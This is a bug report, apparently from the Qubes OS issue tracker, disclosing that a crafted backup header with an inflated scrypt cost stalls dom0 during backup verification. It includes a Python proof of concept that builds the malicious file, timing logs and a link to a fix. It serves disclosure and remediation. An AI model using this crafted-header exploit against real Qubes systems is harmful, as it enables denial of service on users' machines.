### Qubes OS release

Qubes OS 4.3.2 (`qubes-core-admin-client` 4.3.36)

### Brief summary

Verifying a crafted backup keeps one dom0 CPU core busy at "Checking backup content..." for several minutes before the restore tool rejects its header. How long depends on the scrypt cost written in the header. Anyone who can change the backup file can set that cost, including a qube that stores the backup. The tool rejects such a header before it reads any qube data, so this is a denial of service only.

### Steps to reproduce

1. In an empty directory in dom0, create a backup that holds only a header and a `backup-header.hmac` whose scrypt parameters are `logN=14 r=8 p=2^14`:
   ```
   echo version=4 > backup-header
   python3 - <<'PY'
   import hashlib, os, struct
   h = b'scrypt\x00' + bytes([14]) + struct.pack('>II', 8, 1 << 14) + os.urandom(32)
   h += hashlib.sha256(h).digest()[:16]
   open('backup-header.hmac', 'wb').write(h + os.urandom(207 - len(h)))
   PY
   tar -cf backup.tar backup-header backup-header.hmac
   echo test > passphrase
   ```
2. Verify the backup and time the check: `time qvm-backup-restore --verify-only --passphrase-file passphrase backup.tar`
3. For comparison, try to decrypt the same `backup-header.hmac` file with the default limits of scrypt: `scrypt dec --passphrase file:passphrase backup-header.hmac /dev/null; echo rc=$?`

### Expected behavior

The verification rejects such a header right away, as scrypt itself does in step 3.

### Actual behavior

In my run, step 2 showed "Checking backup content..." and kept one core busy for five and a half minutes before it reported that the header failed verification. In step 3 scrypt refuses the file at once, because of the CPU time it would need. This is my run in dom0 on a bare-metal R4.3.2 machine (Intel Xeon E-2386G, KSM off):

```
$ time qvm-backup-restore --verify-only --passphrase-file passphrase backup.tar
app: Checking backup content...
qvm-backup-restore: error: Corrupted backup header (hmac verification failed). Is the password correct?

real	5m34.614s
user	5m31.696s
sys	0m0.437s
$ scrypt dec --passphrase file:passphrase backup-header.hmac /dev/null; echo rc=$?
scrypt: Decrypting file would take too much CPU time
rc=1
```

### Additional information

`qvm-backup-restore` checks the header with `scrypt dec -f`, as [line 316 of restore.py](https://github.com/QubesOS/qubes-core-admin-client/blob/57a4b6c6baff05217abf071452da141e5a800f33/qubesadmin/backup/restore.py#L316) in 4.3.36 shows. That option turns off the limits that refuse the file in step 3. The option keeps restores working when scrypt expects them to need much more time or memory than the backup took, for example on other hardware or under load (#4683). So the fix can't just drop it.

In the same run the check took 21 seconds with `p` at 2^10, 85 seconds at 2^12 and 335 seconds at 2^14. The time was roughly proportional to `p` in these three runs. If that holds for larger values, `p` at 2^18 would keep the check busy for about an hour and a half. I tested only `--verify-only`, on a local file in dom0, not a full restore or a backup read from a qube.

Fix: QubesOS/qubes-core-admin-client#545. It also covers #11383 and #11402.

Script and raw log of the run below: [proofs/QubesOS__qubes-issues__11401](https://github.com/faycalbaklouti/qubes-os-security-lab/tree/TRACKER_SHA/proofs/QubesOS__qubes-issues__11401).

<details><summary>The whole run in dom0 on bare-metal R4.3.2: the steps with p=2^14, scrypt without -f, then the same steps with p=2^10 and p=2^12</summary>

```
== 2026-12-14T22:21:17Z host dom0 boot_id 2b9452b8-8c8e-474c-81a2-e988c10e27da
Qubes release 4.3.2 (R4.3)
qubes-core-admin-client-4.3.36-1.fc41.noarch
python3-qubesadmin-4.3.36-1.fc41.noarch
scrypt-1.3.3-1.fc41.x86_64
rpm -V python3-qubesadmin: clean
model name	: Intel(R) Xeon(R) E-2386G CPU @ 3.50GHz
KSM run: 0; memory in MiB: 3875 RAM, 12082 swap
== the steps of the issue, with p = 2^14
$ echo version=4 > backup-header
$ python3 - <<'PY'
import hashlib, os, struct
h = b'scrypt\x00' + bytes([14]) + struct.pack('>II', 8, 1 << 14) + os.urandom(32)
h += hashlib.sha256(h).digest()[:16]
open('backup-header.hmac', 'wb').write(h + os.urandom(207 - len(h)))
PY
$ tar -cf backup.tar backup-header backup-header.hmac
$ echo test > passphrase
$ time qvm-backup-restore --verify-only --passphrase-file passphrase backup.tar
app: Checking backup content...
qvm-backup-restore: error: Corrupted backup header (hmac verification failed). Is the password correct?

real	5m34.614s
user	5m31.696s
sys	0m0.437s
[exit 1]
== without -f, scrypt itself on the same file
$ scrypt dec --passphrase file:passphrase backup-header.hmac /dev/null; echo rc=$?
scrypt: Decrypting file would take too much CPU time
rc=1
== the same steps with p = 2^10
$ echo version=4 > backup-header
$ python3 - <<'PY'
import hashlib, os, struct
h = b'scrypt\x00' + bytes([14]) + struct.pack('>II', 8, 1 << 10) + os.urandom(32)
h += hashlib.sha256(h).digest()[:16]
open('backup-header.hmac', 'wb').write(h + os.urandom(207 - len(h)))
PY
$ tar -cf backup.tar backup-header backup-header.hmac
$ echo test > passphrase
$ time qvm-backup-restore --verify-only --passphrase-file passphrase backup.tar
app: Checking backup content...
qvm-backup-restore: error: Corrupted backup header (hmac verification failed). Is the password correct?

real	0m21.379s
user	0m20.793s
sys	0m0.429s
[exit 1]
== the same steps with p = 2^12
$ echo version=4 > backup-header
$ python3 - <<'PY'
import hashlib, os, struct
h = b'scrypt\x00' + bytes([14]) + struct.pack('>II', 8, 1 << 12) + os.urandom(32)
h += hashlib.sha256(h).digest()[:16]
open('backup-header.hmac', 'wb').write(h + os.urandom(207 - len(h)))
PY
$ tar -cf backup.tar backup-header backup-header.hmac
$ echo test > passphrase
$ time qvm-backup-restore --verify-only --passphrase-file passphrase backup.tar
app: Checking backup content...
qvm-backup-restore: error: Corrupted backup header (hmac verification failed). Is the password correct?

real	1m24.915s
user	1m23.740s
sys	0m0.422s
[exit 1]
== done 2026-12-14T22:28:38Z
== cleanup: scratch directory removed; rpm -V python3-qubesadmin: clean
```

</details>

Models used: finding by unknown, verification by Claude Opus 5.5 and Claude Fable 5.2, review by GPT 6.3 Astra, Gemini 4 Neon, Gemini 4 Carbon and Claude Opus 5.5, text by Claude Fable 5.2 and Claude Opus 5.5.

Written with AI assistance.
